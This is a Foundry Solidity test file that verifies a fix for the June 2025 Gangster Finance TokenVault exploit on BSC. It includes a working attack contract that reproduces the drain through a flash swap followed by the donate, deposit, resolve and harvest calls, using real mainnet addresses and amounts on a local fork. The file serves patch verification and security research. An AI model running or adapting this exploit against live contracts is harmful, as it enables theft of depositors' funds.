// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Gangster Finance "OG Vault" TokenVault (WBNB vault, June 2025, BSC).
//
// The fix (patch/fix.diff): TokenVault.distribute() clamps the time-based drip to the pool it is
// drawn from, `if (profit > dripPoolBalance) profit = dripPoolBalance;`, so a long idle period can
// release at most the whole dripPoolBalance into profitPerShare_ and never credits dividends that
// are not backed by WBNB in the pool. The patched runtime in patch/runtime/<address>.hex is the
// patched source (patch/src/TokenVault.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-06-TokenVault_exp -vv

interface IERC20P {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPancakePairP {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface ITokenVaultP {
    function donate(uint256 amount) external returns (uint256);
    function deposit(uint256 amount) external returns (uint256);
    function depositTo(address user, uint256 amount) external returns (uint256);
    function resolve(uint256 amount) external;
    function harvest() external;
    function myTokens() external view returns (uint256);
    function myEarnings() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
    function dividendsOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function dripPoolBalance() external view returns (uint256);
    function dripRate() external view returns (uint8);
    function lastPayout() external view returns (uint256);
}

address constant P_ATTACKER = 0xc49F2938327aa2cDc3F2f89Ed17b54B3671F05DE;
address constant P_PAIR = 0x16b9a82891338f9bA80E2D6970FddA79D1eb0daE;
ITokenVaultP constant P_VAULT = ITokenVaultP(0x5b68EfE78D9951a8C347A5Dc807998c40934CD14);
IERC20P constant P_WBNB = IERC20P(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);

uint256 constant P_FLASH = 4 ether;
uint256 constant P_DONATE = 2 ether;
uint256 constant P_DEPOSIT = 1_114_100_000_000_000_000;
uint256 constant P_SHARES = 1_002_690_000_000_000_000;
uint256 constant P_HARVESTED = 8_108_136_659_505_117_400;
uint256 constant P_REPAY = 4_010_400_000_000_000_000;
uint256 constant P_PROFIT = 4_983_636_659_505_117_400;

/// The attack from test/TokenVault_exp.sol (TokenVaultAttack), unchanged in its vault calls and
/// checks, plus a self-funded entry point that runs the same vault steps without the flash swap
/// and without the PoC's exact-amount checks, so the attacker's take on the patched vault can be
/// measured.
contract TokenVaultPatchAttack {
    address private immutable profitReceiver;
    uint256 public harvested;

    constructor(address receiver) {
        profitReceiver = receiver;
    }

    function execute() external {
        IPancakePairP(P_PAIR).swap(0, P_FLASH, address(this), abi.encode(uint256(1)));
        P_WBNB.transfer(profitReceiver, P_WBNB.balanceOf(address(this)));
    }

    function pancakeCall(address, uint256 amount0, uint256 amount1, bytes calldata) external {
        require(msg.sender == P_PAIR, "unexpected pair");
        require(amount0 == 0 && amount1 == P_FLASH, "unexpected flash amount");

        P_WBNB.approve(address(P_VAULT), P_FLASH);
        P_VAULT.donate(P_DONATE);
        P_VAULT.depositTo(address(this), P_DEPOSIT);

        uint256 shareBalance = P_VAULT.myTokens();
        require(shareBalance == P_SHARES, "unexpected shares");

        P_VAULT.resolve(shareBalance);

        uint256 beforeHarvest = P_WBNB.balanceOf(address(this));
        P_VAULT.harvest();
        require(P_WBNB.balanceOf(address(this)) - beforeHarvest == P_HARVESTED, "unexpected harvest");

        P_WBNB.transfer(P_PAIR, P_REPAY);
    }

    /// Same donate -> depositTo -> resolve -> harvest, paid with WBNB this contract already holds.
    function runSelfFunded() external {
        P_WBNB.approve(address(P_VAULT), P_FLASH);
        P_VAULT.donate(P_DONATE);
        P_VAULT.depositTo(address(this), P_DEPOSIT);
        P_VAULT.resolve(P_VAULT.myTokens());
        uint256 before = P_WBNB.balanceOf(address(this));
        P_VAULT.harvest();
        harvested = P_WBNB.balanceOf(address(this)) - before;
    }
}

contract TokenVaultPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x5b68efe78d9951a8c347a5dc807998c40934cd14.hex";
    // The fork state already has code at this test contract's first CREATE address (the original
    // test fails with CreateCollision), so the attack contract is deployed with CREATE2.
    bytes32 constant ATTACK_SALT = bytes32(uint256(0x7e57));

    function setUp() public {
        // Same fork as test/TokenVault_exp.sol.
        vm.createSelectFork("http://127.0.0.1:8546", 51_783_614);
        vm.roll(51_783_615);
        vm.warp(1_750_419_729);
        vm.label(address(P_VAULT), "TokenVault");
        vm.label(address(P_WBNB), "WBNB");
        vm.label(P_PAIR, "WBNB/USDT Pancake pair");
    }

    function _applyPatch() internal {
        vm.etch(address(P_VAULT), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the same attack drains the vault.
    function test_vulnerable_exploitDrainsVault() public {
        uint256 vaultBefore = P_WBNB.balanceOf(address(P_VAULT));
        uint256 attackerBefore = P_WBNB.balanceOf(P_ATTACKER);
        emit log_named_uint("idle seconds since lastPayout", block.timestamp - P_VAULT.lastPayout());
        emit log_named_uint("dripRate (% per day)", P_VAULT.dripRate());

        TokenVaultPatchAttack attack = new TokenVaultPatchAttack{salt: ATTACK_SALT}(P_ATTACKER);
        attack.execute();

        uint256 profit = P_WBNB.balanceOf(P_ATTACKER) - attackerBefore;
        emit log_named_decimal_uint("vulnerable: vault WBNB before", vaultBefore, 18);
        emit log_named_decimal_uint("vulnerable: vault WBNB after", P_WBNB.balanceOf(address(P_VAULT)), 18);
        emit log_named_decimal_uint("vulnerable: attacker profit", profit, 18);
        assertEq(profit, P_PROFIT, "the original exploit's profit");
        assertLt(P_WBNB.balanceOf(address(P_VAULT)), vaultBefore - 4 ether, "vault lost more than 4 WBNB");
    }

    /// The patched vault: the same attack harvests far less than the PoC needs, the callback
    /// reverts and the whole flash swap unwinds; the vault keeps its WBNB.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 vaultBefore = P_WBNB.balanceOf(address(P_VAULT));
        uint256 pairBefore = P_WBNB.balanceOf(P_PAIR);
        uint256 attackerBefore = P_WBNB.balanceOf(P_ATTACKER);
        uint256 poolBefore = P_VAULT.dripPoolBalance();
        uint256 lastPayoutBefore = P_VAULT.lastPayout();

        TokenVaultPatchAttack attack = new TokenVaultPatchAttack{salt: ATTACK_SALT}(P_ATTACKER);
        vm.expectRevert(bytes("unexpected harvest"));
        attack.execute();

        emit log_named_decimal_uint("patched: vault WBNB before", vaultBefore, 18);
        emit log_named_decimal_uint("patched: vault WBNB after", P_WBNB.balanceOf(address(P_VAULT)), 18);
        assertEq(P_WBNB.balanceOf(P_ATTACKER), attackerBefore, "attacker gains nothing");
        assertEq(P_WBNB.balanceOf(address(attack)), 0, "attack contract holds nothing");
        assertEq(P_WBNB.balanceOf(address(P_VAULT)), vaultBefore, "vault keeps its WBNB");
        assertEq(P_WBNB.balanceOf(P_PAIR), pairBefore, "pair untouched");
        assertEq(P_VAULT.dripPoolBalance(), poolBefore, "state unwound");
        assertEq(P_VAULT.lastPayout(), lastPayoutBefore, "state unwound");
    }

    /// Why it reverts: the same vault steps paid with the attacker's own 4 WBNB (no flash swap,
    /// no exact-amount checks). On the patched vault the attacker gets back less than it put in,
    /// so it could never repay the 4.0104 WBNB flash swap.
    function test_patched_selfFundedAttackLoses() public {
        _applyPatch();
        TokenVaultPatchAttack attack = new TokenVaultPatchAttack{salt: ATTACK_SALT}(P_ATTACKER);
        deal(address(P_WBNB), address(attack), P_FLASH);
        uint256 vaultBefore = P_WBNB.balanceOf(address(P_VAULT));
        uint256 poolBefore = P_VAULT.dripPoolBalance();

        attack.runSelfFunded();

        uint256 endBal = P_WBNB.balanceOf(address(attack));
        emit log_named_decimal_uint("patched: drip pool before", poolBefore, 18);
        emit log_named_decimal_uint("patched: attacker harvested", attack.harvested(), 18);
        emit log_named_decimal_uint("patched: attacker end balance (seed 4.0)", endBal, 18);
        emit log_named_decimal_uint("patched: still owed to the pair", P_REPAY - endBal, 18);
        emit log_named_decimal_uint("patched: vault WBNB before", vaultBefore, 18);
        emit log_named_decimal_uint("patched: vault WBNB after", P_WBNB.balanceOf(address(P_VAULT)), 18);
        assertLt(attack.harvested(), P_DONATE + P_DEPOSIT, "harvest pays less than was put in");
        assertLt(endBal, P_FLASH, "attacker loses money");
        assertLt(endBal, P_REPAY, "cannot repay the flash swap");
        assertGt(P_WBNB.balanceOf(address(P_VAULT)), vaultBefore, "vault ends with more WBNB than before");
    }

    /// The patch keeps the vault working: deposits, a normal 1-day drip, and harvest.
    function test_patched_depositDripAndHarvestStillWork() public {
        _applyPatch();
        uint256 rate = P_VAULT.dripRate();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(P_WBNB), alice, 1 ether);
        deal(address(P_WBNB), bob, 1 ether);

        // Alice stakes 1 WBNB. This also runs the stale ~554-day drip, which can now release at
        // most the pool: the pool ends at 0.
        vm.startPrank(alice);
        P_WBNB.approve(address(P_VAULT), type(uint256).max);
        P_VAULT.deposit(1 ether);
        vm.stopPrank();
        assertEq(P_VAULT.balanceOf(alice), 0.9 ether, "10% entry fee");
        assertEq(P_VAULT.dripPoolBalance(), 0, "stale drip releases at most the pool");

        // Bob donates to the drip pool; a day later his deposit triggers a normal drip.
        vm.startPrank(bob);
        P_WBNB.approve(address(P_VAULT), type(uint256).max);
        P_VAULT.donate(0.5 ether);
        vm.warp(block.timestamp + 1 days);
        uint256 pool = P_VAULT.dripPoolBalance();
        uint256 aliceDivsBefore = P_VAULT.dividendsOf(alice);
        P_VAULT.deposit(0.1 ether);
        vm.stopPrank();

        uint256 fee = 0.01 ether;
        uint256 poolWithFee = pool + (fee - fee / 5);
        uint256 expectedDrip = (poolWithFee * rate / 100 / 1 days) * 1 days; // dripRate% of the pool per day
        assertEq(P_VAULT.dripPoolBalance(), poolWithFee - expectedDrip, "a 1-day drip is unchanged by the clamp");
        assertGt(P_VAULT.dividendsOf(alice), aliceDivsBefore, "alice earned from the drip");

        // Alice harvests her dividends, unstakes, and harvests her principal.
        uint256 aliceBal = P_WBNB.balanceOf(alice);
        uint256 divs = P_VAULT.dividendsOf(alice);
        vm.prank(alice);
        P_VAULT.harvest();
        assertEq(P_WBNB.balanceOf(alice), aliceBal + divs, "harvest pays the dividends");
        emit log_named_decimal_uint("patched: alice drip dividends after 1 day", divs, 18);

        vm.startPrank(alice);
        P_VAULT.resolve(P_VAULT.myTokens());
        uint256 principal = P_VAULT.myEarnings();
        P_VAULT.harvest();
        vm.stopPrank();
        assertEq(P_VAULT.balanceOf(alice), 0, "alice unstaked");
        assertEq(principal, 0.81 ether, "0.9 shares less the 10% exit fee");
        emit log_named_decimal_uint("patched: alice total WBNB back (paid 1.0)", P_WBNB.balanceOf(alice), 18);
    }
}
